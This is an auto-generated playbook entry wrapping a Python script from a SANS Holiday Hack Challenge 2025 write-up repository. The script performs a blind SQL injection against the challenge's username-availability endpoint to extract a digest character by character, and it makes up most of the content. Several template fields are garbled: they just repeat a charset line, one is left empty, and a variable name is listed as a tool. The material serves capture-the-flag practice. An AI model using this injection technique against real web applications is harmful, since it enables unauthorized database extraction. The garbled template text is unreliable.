# digest extractor

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4A6996D06FE9C69B`
> Repository: beta-j/SANS-Holiday-Hack-Challenge-2025
> Original path: Code/digest-extractor.py
> Source: https://github.com/beta-j/SANS-Holiday-Hack-Challenge-2025/blob/ae52c4eae2f1b890bdcd4006494744d391f3b5fe/Code/digest-extractor.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** SANS Holiday Hack Challenge 2025
**Difficulty:** 

## Description

charset = string.ascii_letters + string.digits + "_-{}[]():;,.!@#$%^&*?/\\|+="

## Concept

charset = string.ascii_letters + string.digits + "_-{}[]():;,.!@#$%^&*?/\\|+="

## Objective

Use the documented digest extractor script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- digest extractor
- miscellaneous

## Tools

dig

## Phases

### analysis: Review the documented script

charset = string.ascii_letters + string.digits + "_-{}[]():;,.!@#$%^&*?/\\|+="

**Expected:** The script's inputs and assumptions match the target.

### exploitation: digest extractor

Run the documented digest extractor script with challenge-specific values.

```python
import requests
import string

BASE = "https://hhc25-smartgnomehack-prod.holidayhackchallenge.com/userAvailable"
USERNAME = "bruce"   # or "bruce"

#charset = string.ascii_letters + string.digits + "_-{}[]():;,.!@#$%^&*?/\\|+="
charset="0123456789abcdef-"
def test_payload(payload):
    r = requests.get(BASE, params={"username": payload})
    try:
        return r.json()
    except:
        return {}

def find_digest():
    digest = ""
    pos = 0

    while True:
        found_char = None
        for ch in charset:
            payload = f'{USERNAME}" AND SUBSTRING(c.digest,{pos},1)="{ch}" --'
            resp = test_payload(payload)

            if "available" in resp and resp["available"] == False:
                found_char = ch
                digest += ch
                print(f"[{pos}] = {ch}")
                break

        if not found_char:
            print("End of digest string.")
            break

        pos += 1

    return digest

dig = find_digest()
print("Digest =", dig)
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `beta-j/SANS-Holiday-Hack-Challenge-2025`
- Path: `Code/digest-extractor.py`
- Commit: `ae52c4eae2f1b890bdcd4006494744d391f3b5fe`
- URL: https://github.com/beta-j/SANS-Holiday-Hack-Challenge-2025/blob/ae52c4eae2f1b890bdcd4006494744d391f3b5fe/Code/digest-extractor.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
